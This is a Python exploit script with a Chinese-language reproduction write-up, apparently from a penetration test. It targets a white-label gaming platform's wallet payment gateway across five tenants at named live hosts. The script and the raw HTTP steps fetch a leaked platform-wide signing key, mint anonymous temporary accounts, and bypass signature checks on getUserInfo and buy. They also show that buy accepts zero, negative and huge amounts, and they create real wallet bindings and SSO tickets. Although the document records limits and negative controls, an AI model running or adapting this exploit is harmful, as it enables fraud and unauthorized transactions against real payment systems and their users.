#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WG-lobby 白标盘 NO钱包支付网关 —— 请求签名(sign)完全未校验的差分验证

结论（siteCode=1863 / CNY 实测；1090 / 2012 平台级同型）
  /pay/wallet/no/getUserInfo 与 /pay/wallet/no/buy 要求前端带
      sign = md5(按键名升序 "k=v" 用 "&" 连接 + "&key=" + signKey)
  并以请求头 Sign-key: <signKey 末 4 位> 提示密钥，
  但服务端对 sign 完全不校验：正确签名 / 全 0 假签名 / 完全省略 sign 三态返回逐字段等价。
  signKey 本身由 /hall/api/finance/pay/NOPayList 匿名明文下发，且为平台级单一密钥
  （1863/2012/1090/1185/2122 五租户相同）。

边界（务必一起验，避免夸大）
  * 钱包侧仍强制「会话 token ↔ merchantMemberNo/userId」绑定：
    换他人 uid → getUserInfo 311010 / buy 311017。
  * buy 不校验金额（0 / -1 / 1e6 / 99999999 均 success），
    会为持会话账号生成钱包侧绑定与 88.88 展示余额，但 hall 侧 orderListV4 无订单落库。

前置
  1) /hall/api 可达，已知 siteCode 与该租户启用币种（1863/1090 → CNY，错币种回 410099）；
  2) 匿名 getSysInfo 取 staticToken；k1 = md5(token+md5hex(token))[2:18]；
     IV = 5421698523412578，AES-128-CBC + zeroPad + base64；
  3) 匿名 POST /hall/api/member/temporaryAccountLogin%0a 铸自控临时号；
  4) 无既有账号、无 Cookie、无设备态；
  5) 有系统代理时 requests 必须 trust_env=False，否则代理页会造出假 200。
  依赖：pip install requests pycryptodome

用法
  python3 wg_lobby_wallet_no_sign_bypass.py \
      --hall https://d1unp15hrp7ngf.cloudfront.net --site 1863 --currency CNY \
      [--pay https://d23b589l4be0kc.cloudfront.net]

判据
  getUserInfo: good / "0"*32 / 无 sign 三态均 200 code=0 且 data.bind 与 rmbBalance 同值 → 成立。
  buy:        三态均 200 code=0 success=true 且 buyUrl 含 matchToken=<32hex>；
              amount=0/-1/1e6/99999999 仍 success → 金额校验也缺失。
  阴性对照:   token=static/随机/缺省 → 311010；他人 merchantMemberNo → 311010；他人 userId → 311017。
"""
import argparse
import base64
import hashlib
import json
import sys
import time
import uuid
from urllib.parse import urlparse

import requests
import urllib3
from Crypto.Cipher import AES

urllib3.disable_warnings()
IV = b"5421698523412578"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"


def md5(s):
    return hashlib.md5(s.encode()).hexdigest()


def k1of(token):
    return md5(token + md5(token))[2:18].encode()


def pad(b):
    return b + b"\x00" * ((-len(b)) % 16)


def enc(obj, key):
    raw = obj.encode() if isinstance(obj, str) else json.dumps(
        obj, separators=(",", ":"), ensure_ascii=False).encode()
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(pad(raw))).decode()


def dec_raw(b64, key):
    return AES.new(key, AES.MODE_CBC, IV).decrypt(
        base64.b64decode(b64 + "=" * ((4 - len(b64) % 4) % 4)))


def local_sign(d, signkey):
    """前端算法: md5(按键名升序的 k=v&... + "&key=" + signKey)"""
    return md5("&".join("%s=%s" % (k, d[k]) for k in sorted(d)) + "&key=" + signkey)


class Ctx(object):
    def __init__(self, hall, site, cur):
        self.hall, self.site, self.cur = hall.rstrip("/"), str(site), str(cur)
        self.s = requests.Session()
        self.s.trust_env = False
        self.s.verify = False
        self.s.headers.update({"User-Agent": UA})

    # ---- 通用头 ----
    def hdr(self, token=None, extra=None, cipher=False):
        h = {"siteCode": self.site, "SiteCode": self.site, "currency": self.cur,
             "x-version": "9", "platformType": "5", "language": "zh-CN",
             "devicetype": "3", "deviceOsType": "4", "os_type": "4",
             "Content-Type": "text/plain" if cipher else "application/json"}
        if token is not None:
            h["token"] = token
        if cipher:
            h["x-data-mode"] = "chipher"
        if extra:
            h.update(extra)
        return h

    def sysinfo(self):
        r = self.s.get(self.hall + "/hall/api/gohal/getSysInfo",
                       params={"os_type": 4, "now": 1},
                       headers=self.hdr(""), timeout=20)
        tok = ((r.json().get("data") or {}).get("token") or "").strip()
        if not tok:
            sys.exit("[!] getSysInfo 无 data.token")
        return tok

    def nopaylist(self, static):
        r = self.s.post(self.hall + "/hall/api/finance/pay/NOPayList",
                        data=enc({}, k1of(static)),
                        headers=self.hdr(static, cipher=True), timeout=25)
        txt = r.text.strip()
        if txt.startswith("{"):
            return r.json()
        return json.loads(dec_raw(txt, k1of(static)).rstrip(b"\x00").decode("utf-8", "replace"))

    def temp_login(self, static):
        dev = str(uuid.uuid4())
        lid = uuid.uuid4().hex[:10]
        body = {"domain": self.hall, "clientType": 5, "os_type": 4, "platformType": "1001",
                "fromClub": 2, "token": static, "version": 9, "currency": self.cur,
                "time": int(time.time()), "registerLink": self.hall + "/",
                "localUserid": lid, "localUsername": "try" + lid,
                "agent_type": 2, "agent_code": "1"}
        r = self.s.post(self.hall + "/hall/api/member/temporaryAccountLogin%0a",
                        data=enc(body, k1of(static)),
                        headers=self.hdr(static, {"device": dev}, cipher=True), timeout=25)
        raw = dec_raw(r.text.strip(), k1of(static)).rstrip(b"\x00").decode("utf-8", "replace")
        obj = json.JSONDecoder().raw_decode(raw[raw.find("{"):])[0]
        d = obj.get("data") or {}
        if not d.get("session_key"):
            sys.exit("[!] 未铸出临时会话: %s" % json.dumps(obj, ensure_ascii=False)[:300])
        print("[+] temp account uid=%s session_key=%s... accType=%s"
              % (d.get("username"), str(d.get("session_key"))[:8], d.get("account_type")))
        return str(d["session_key"]), str(d["username"])


def call(sess, pay, path, body, token=None, extra=None):
    h = {"siteCode": sess.site, "SiteCode": sess.site, "currency": sess.cur,
         "x-version": "9", "platformType": "5", "language": "zh-CN",
         "devicetype": "3", "deviceOsType": "4", "os_type": "4",
         "Content-Type": "application/json"}
    if token is not None:
        h["token"] = token
    if extra:
        h.update(extra)
    try:
        r = sess.s.post(pay + path, data=json.dumps(body, ensure_ascii=False),
                        headers=h, timeout=25)
        return r.status_code, r.text
    except Exception as e:
        return 0, "ERR %r" % e


def short(txt, n=260):
    return str(txt)[:n].replace("\n", " ")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--hall", default="https://d1unp15hrp7ngf.cloudfront.net")
    ap.add_argument("--site", default="1863")
    ap.add_argument("--currency", default="CNY")
    ap.add_argument("--pay", default="", help="NO钱包网关 host；空则用 NOPayList data.url 的 scheme://netloc")
    ap.add_argument("--other-uid", default="727242107", help="阴性对照用的他人 uid")
    args = ap.parse_args()

    c = Ctx(args.hall, args.site, args.currency)

    # 1) 匿名 staticToken
    static = c.sysinfo()
    print("[1] staticToken=%s..." % static[:8])

    # 2) 匿名 signKey / merchAgentId / pay host
    np = c.nopaylist(static)
    d = np.get("data") or {}
    signkey = d.get("signKey") or ""
    chans = d.get("list") or []
    if not signkey or not chans:
        sys.exit("[!] NOPayList 未下发 signKey/list（该租户可能未配 walletpay）")
    mid = str(chans[0].get("merchAgentId"))
    pay = args.pay.rstrip("/") if args.pay else ""
    if not pay:
        u = urlparse(d.get("url") or "")
        pay = "%s://%s" % (u.scheme, u.netloc)
    print("[2] signKey=%s**** (len=%d) merchAgentId=%s merchCode=%s pay=%s"
          % (signkey[:4], len(signkey), mid, chans[0].get("merchCode"), pay))

    # 3) 匿名铸自控临时号
    sk, uid = c.temp_login(static)
    extra = {"UserId": uid, "Sign-key": signkey[-4:], "Web-Version": "9"}

    def gi_body(member, sign="good"):
        b = {"siteCode": args.site, "merchantMemberNo": str(member),
             "merchantId": mid, "time": int(time.time())}
        if sign == "good":
            b["sign"] = local_sign(b, signkey)
        elif sign == "bad":
            b["sign"] = "0" * 32
        return b

    def buy_body(u, sign="good", amount="1"):
        b = {"siteCode": args.site, "merchantId": mid, "time": int(time.time()),
             "userId": str(u), "amount": str(amount)}
        if sign == "good":
            b["sign"] = local_sign(b, signkey)
        elif sign == "bad":
            b["sign"] = "0" * 32
        return b

    print("\n=== A. getUserInfo 三态差分（核心判据）===")
    for tag in ("good", "bad", "none"):
        st, txt = call(c, pay, "/pay/wallet/no/getUserInfo", gi_body(uid, tag), sk, extra)
        print("  [%-4s] %s %s" % (tag, st, short(txt)))
        time.sleep(0.3)

    print("\n=== B. getUserInfo 阴性对照（会话-uid 绑定应仍生效）===")
    for tag, tok, mm in (("static-token", static, uid),
                         ("random-token", "deadbeef" * 5, uid),
                         ("no-token", None, uid),
                         ("other-uid", sk, args.other_uid)):
        st, txt = call(c, pay, "/pay/wallet/no/getUserInfo", gi_body(mm, "good"), tok, extra)
        print("  [%-12s] %s %s" % (tag, st, short(txt)))
        time.sleep(0.3)

    print("\n=== C. buy 三态差分 + 金额不校验 ===")
    for tag, amt in (("good", "1"), ("bad", "1"), ("none", "1"),
                     ("none", "0"), ("none", "-1"), ("none", "1000000"), ("none", "99999999")):
        st, txt = call(c, pay, "/pay/wallet/no/buy", buy_body(uid, tag, amt), sk, extra)
        print("  [sign=%-4s amount=%-9s] %s %s" % (tag, amt, st, short(txt)))
        time.sleep(0.4)

    print("\n=== D. buy 阴性对照（他人 userId）===")
    st, txt = call(c, pay, "/pay/wallet/no/buy", buy_body(args.other_uid, "bad"), sk, extra)
    print("  [other-uid] %s %s" % (st, short(txt)))

    print("\n判读: A 段三态均为 code=0 且 data.bind/rmbBalance 同值 => sign 校验被完全旁路；"
          "\n      B 段出现 311010 / D 段出现 311017 => 会话-uid 绑定仍生效，签名旁路不直接等于他人数据。")


if __name__ == "__main__":
    main()

---
---

# 附：平台级（多租户）复现 —— 纯 HTTP，不依赖上面的脚本

2026-11-12 finding 1141 补测。同一把平台级 signKey 与同一套 NO 钱包校验逻辑覆盖
1863 / 2012 / 1090 / 1185 / 2122 五个租户；网关 d28sv6t2zi4o72.cloudfront.net
（源站 146.103.68.121）按 `siteCode` 头做后端路由。

五租户 NOPayList 全部 code=1，返回的 `signKey` 完全相同（32 位，值已脱敏，现场取即可），
各自 `data.url` 指向自己的 pay 主机，形态统一为 `https://<pay-host>/pay/paysubmit/<siteCode>`：
1863→d23b589l4be0kc / 2012→d36amrn93xf2bs / 1090→d28sv6t2zi4o72 /
1185→d3jwoykbo19lj6 / 2122→d3ad86eyq9pzaw。
`/pay/wallet/no/{getUserInfo,buy}` 在这 5 个 pay 主机上均存在，未签名时回同一组
311010 / 311017 错误 → 同一 pay 镜像。

## 步骤 1：匿名取 staticToken
```
GET /hall/api/gohal/getSysInfo?os_type=4 HTTP/1.1
Host: <hall-gateway>
siteCode: <tenant>
currency: CNY

200 {"code":1,"data":{"token":"<staticToken>",...}}
```
k1 = md5(staticToken + md5hex(staticToken))[2:18]；IV=5421698523412578；AES-128-CBC + zeroPad + base64。

## 步骤 2：匿名读 signKey、商户号与 pay 主机
```
POST /hall/api/finance/pay/NOPayList HTTP/1.1
Host: <hall-gateway>
siteCode: <tenant>
currency: CNY
x-data-mode: chipher
content-type: application/json

<base64(AES-128-CBC(k1, IV, zeroPad("{}")))>

200 {"code":1,"data":{"url":"https://<pay-host>/pay/paysubmit/<tenant>",
     "list":[{"merchAgentId":<id>,"merchCode":"walletpay",...}],"count":2,
     "signKey":"<32 位，平台级同一把>"}}
```
判据：换 siteCode 对 1863/2012/1090/1185/2122 全 code=1 且 signKey 相同 ⇒ 密钥平台级泄露，
一次拿到即覆盖全部租户。

## 步骤 3：匿名铸自控临时号
```
POST /hall/api/member/temporaryAccountLogin%0a HTTP/1.1
Host: <hall-gateway>
siteCode: <tenant>
currency: CNY
x-data-mode: chipher

<k1 加密的临时登录体>

200 {"code":1,"data":{"account_type":10,"username":"<uid>","session_key":"<sk>"}}
```
若 wallet 侧要求加密体，会话信封 k2 = md5(session_key + uid)[:16]。

## 步骤 4：getUserInfo 三态差分（核心判据）
```
POST /pay/wallet/no/getUserInfo HTTP/1.1
Host: <pay-host>
siteCode: <tenant>
currency: CNY
x-object-id: {"uid":"<uid>"}
Sign-key: <signKey 末 4 位>

{"siteCode":"<tenant>","merchantMemberNo":"<uid>","merchantId":"<merchAgentId>",
 "time":<t>,"sign":"00000000000000000000000000000000"}

200 {"code":1,"msg":"返回成功","data":{"bind":2,"rmbBalance":"0",...}}
```
sign=正确值 / 32 个 0 / 完全不带 sign，三次逐字段等价 ⇒ 服务端不校验 sign。
（注意：1863 的 pay 镜像回 `code=0`，1090/2012 回 `code=1` + `msg=返回成功`，
判据看「三态等价」，不要硬编码 code 值。）

## 步骤 5：无签名建单、铸出钱包 SSO 票据
```
POST /pay/wallet/no/buy HTTP/1.1
Host: <pay-host>
siteCode: <tenant>
currency: CNY
x-object-id: {"uid":"<uid>"}
Sign-key: <signKey 末 4 位>

{"siteCode":"<tenant>","merchantId":"<merchAgentId>","time":<t>,
 "userId":"<uid>","amount":"1"}          ← 不带 sign

200 {"code":1,"data":{"state":2,"userAccount":"<数字>",
     "buyUrl":"https://<wallet>/h5/landing?...&matchToken=<32hex>&orderType=8"}}
```

## 本轮实测数据
- 1090：临时号 uid=611381705，merchAgentId=131329，buy → userAccount=100965187
- 2012：临时号 uid=886244817，buy → userAccount=100995539
- 1863：见 finding 1126（uid=911348736，merchAgentId=41329，merchCode=walletpay）

## 边界（未突破，勿夸大）
- 钱包侧仍校验「会话 token ↔ merchantMemberNo / userId」：换他人 uid → 311010（getUserInfo）/
  311017（buy）。签名旁路 ≠ 读他人钱包余额或动他人资金。
- 下游钱包 landing（如 gametransfer.*.app）从执行机出口被 Cloudflare 403，故止于铸票，
  未复放钱包会话；matchToken 只证明票据生成成功。
- buy 会在钱包侧为持会话账号真实建立绑定（bind 2→1、展示余额 88.88），属钱包侧展示值，
  非 hall 入账；仅授权范围内执行并记录 uid 便于清理。